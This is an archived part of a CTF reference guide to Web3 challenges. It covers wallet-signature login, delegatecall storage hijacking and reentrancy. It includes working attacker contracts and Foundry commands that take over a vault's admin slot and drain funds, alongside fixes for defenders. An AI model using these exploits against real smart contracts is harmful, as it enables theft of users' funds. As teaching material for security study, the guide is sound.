# CTF Web - Web3 / Blockchain Challenges (archived sections)

<!-- Moved out of ctf-web/web3.md by the diet (step 5). Each block below is the pre-diet text of
     one section or line range; reduced sections are archived whole, including the
     lines that stayed in the live file. See DIET_REPORT.md. -->

## Challenge Infrastructure Pattern

<!-- diet: reduce | concept | pre-diet lines 29-54 | Standard eth_account personal_sign login script; keep the lowercase-address pitfall and bundle.js note -->
### Auth Implementation (Python)
```python
from eth_account import Account
from eth_account.messages import encode_defunct
import requests

acct = Account.from_key(PRIVATE_KEY)
s = requests.Session()
nonce = s.get(f'{BASE}/api/auth/nonce').json()['nonce']
msg = encode_defunct(text=nonce)
sig = acct.sign_message(msg)
r = s.post(f'{BASE}/api/auth/login', json={
    'signedNonce': '0x' + sig.signature.hex(),
    'nonce': nonce,
    'account': acct.address.lower()  # Challenge-specific: this server expected lowercase
})
s.cookies.set('token', r.json()['token'])
```

**Key notes:**
- Some CTF servers expect lowercase addresses (not EIP-55 checksummed) — check the frontend JS to confirm. This is NOT universal; other challenges may require checksummed format
- Bundle.js contains chain ID, contract addresses, and auth flow details
- Use `cast` (Foundry) for on-chain interactions: `cast call`, `cast send`, `cast storage`

---

<!-- diet: archive | concept | pre-diet lines 110-118 | bytes32 left-aligned ASCII with zero padding is basic Solidity; the example is one challenge's string -->
## Solidity bytes32 String Encoding

`bytes32("0xAnan or Tensai?")` stores ASCII left-aligned with zero padding:
```text
0x3078416e616e206f722054656e7361693f000000000000000000000000000000
```

---

<!-- diet: archive | writeup | pre-diet lines 119-133 | House of Illusions command transcript: plain forge create / cast send calls, the insights live in the sections above -->
## Complete Exploit Flow (House of Illusions)

```bash
export PATH="$PATH:$HOME/.foundry/bin"
RPC="https://ethereum-sepolia-rpc.publicnode.com"

forge create src/IllusionHouse.sol:IllusionHouse --private-key $KEY --rpc-url $RPC --broadcast
cast send $PROXY "reframe(address)" $NEW_IMPL --private-key $KEY --rpc-url $RPC
cast send $PROXY $CRAFTED_CALLDATA --private-key $KEY --rpc-url $RPC
cast send $PROXY "appointCurator(address)" $MY_ADDR --private-key $KEY --rpc-url $RPC
cast call $FACTORY "isSolved(address)(bool)" $MY_ADDR --rpc-url $RPC
```

---

<!-- diet: reduce | writeup | pre-diet lines 134-181 | EHAX 2026 but body is textbook delegatecall storage-layout abuse with generic contract and cast commands; keep key insight -->
## Delegatecall Storage Context Abuse (EHAX 2026)

**Pattern (Heist v1):** Vault contract with `execute()` that does `delegatecall` to a governance contract. `setGovernance()` has **no access control**.

**Storage layout awareness:** `delegatecall` runs callee code in caller's storage context. If vault has:
- Slot 0: `paused` (bool) + `fee` (uint248) — packed
- Slot 1: `admin` (address)
- Slot 2: `governance` (address)

Writing to slot 0/1 in the delegated contract modifies the vault's `paused` and `admin`.

**Attack chain:**
1. Deploy attacker contract matching vault's storage layout
2. `setGovernance(attacker_address)` — no access control
3. `execute(abi.encodeWithSignature("attack(address)", player))` — delegatecall
4. Attacker's `attack()` writes `paused=false` to slot 0, `admin=player` to slot 1
5. `withdraw()` — now authorized as admin with vault unpaused

```solidity
contract Attacker {
    bool public paused;      // slot 0 (match vault layout)
    uint248 public fee;      // slot 0
    address public admin;    // slot 1
    address public governance; // slot 2

    function attack(address _newAdmin) public {
        paused = false;
        admin = _newAdmin;
    }
}
```

```bash
# Deploy attacker
forge create Attacker.sol:Attacker --rpc-url $RPC --private-key $KEY
# Hijack governance
cast send $VAULT "setGovernance(address)" $ATTACKER --rpc-url $RPC --private-key $KEY
# Execute delegatecall
CALLDATA=$(cast calldata "attack(address)" $PLAYER)
cast send $VAULT "execute(bytes)" $CALLDATA --rpc-url $RPC --private-key $KEY
# Drain
cast send $VAULT "withdraw()" --rpc-url $RPC --private-key $KEY
```

**Key insight:** Always check if `setGovernance()` / `setImplementation()` / upgrade functions have access control. Unprotected governance setters + delegatecall = full storage control.

---

<!-- diet: archive | concept | pre-diet lines 288-363 | Textbook reentrancy: vulnerable bank, attacker contract, CEI fix -->
## Reentrancy Attack - DAO Pattern (DefCamp 2017)

**Pattern:** A `withdraw()` function sends ETH via `msg.sender.call.value(amount)()` before updating the sender's balance. A malicious contract's fallback function re-calls `withdraw()` recursively, draining funds before the balance is ever zeroed.

```solidity
// Vulnerable contract:
contract VulnerableBank {
    mapping(address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint amount = balances[msg.sender];
        require(amount > 0);
        // BUG: sends ETH before updating state
        (bool success,) = msg.sender.call{value: amount}("");
        require(success);
        balances[msg.sender] = 0;   // too late — attacker re-entered before this line
    }
}
```

```solidity
// Attacker contract:
contract Attacker {
    VulnerableBank public target;
    uint public count;

    constructor(address _target) {
        target = VulnerableBank(_target);
    }

    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    // Fallback: re-enters withdraw() while balance hasn't been zeroed yet
    receive() external payable {
        if (count < 10 && address(target).balance >= msg.value) {
            count++;
            target.withdraw();   // re-entrant call
        }
    }
}
```

```python
# Deploy and trigger via web3.py / Foundry:
# forge create Attacker --constructor-args $VULNERABLE_ADDR --rpc-url $RPC --private-key $KEY
# cast send $ATTACKER "attack()" --value 1ether --rpc-url $RPC --private-key $KEY
```

**Fix patterns:**
```solidity
// Option 1: Checks-Effects-Interactions (zero balance BEFORE sending)
function withdraw() public {
    uint amount = balances[msg.sender];
    require(amount > 0);
    balances[msg.sender] = 0;           // effect first
    (bool success,) = msg.sender.call{value: amount}("");
    require(success);
}

// Option 2: Use transfer() — gas-limited to 2300 (not enough for re-entry)
payable(msg.sender).transfer(amount);

// Option 3: ReentrancyGuard (OpenZeppelin)
```

**Key insight:** External calls via `call.value()` before state updates create reentrancy — the attacker's fallback re-enters the vulnerable function before the first call completes. The DAO hack (2016) drained $60M using this exact pattern. Always zero balances or use a mutex before making external calls.

---

<!-- diet: archive | concept | pre-diet lines 364-384 | Generic ecrecover malleability/replay, predictable randomness and nonce-reuse advice -->
## Signature and Randomness Weaknesses

Solidity contracts often verify signatures with `ecrecover` and derive randomness from on-chain state. Common CTF pitfalls:

**Signature malleability/replay:** `ecrecover` accepts the low-`s` and high-`s` forms of the same signature, and a signature is valid for any message it was not bound to. Bind signatures to the contract, signer, nonce, chain ID, and expiry (EIP-712), and track used nonces.

```solidity
bytes32 digest = keccak256(abi.encodePacked(nonce, msg.sender, amount));
address signer = ecrecover(digest, v, r, s);
require(signer == owner, "bad sig");
require(!used[nonce], "replay");
used[nonce] = true;
```

**Predictable randomness:** `block.timestamp`, `blockhash`, and `block.prevrandao` are not secret and can be influenced by miners/validators or known in advance. Never use them for lotteries or key generation; prefer VRF (e.g., Chainlink) or a commit-reveal with front-running checks.

**ECDSA nonce reuse / partial nonces:** Reused or biased `k` values leak the private key (see [ctf-crypto/ecc-attacks.md](../ctf-crypto/ecc-attacks.md)). On-chain signatures with repeated `r` values are instantly crackable.

**Key insight:** Web3 "crypto" bugs are usually signature binding and randomness quality problems, not broken ciphers — check `ecrecover` usage, nonce tracking, and any on-chain RNG before reaching for the signature-math in `ctf-crypto/`.
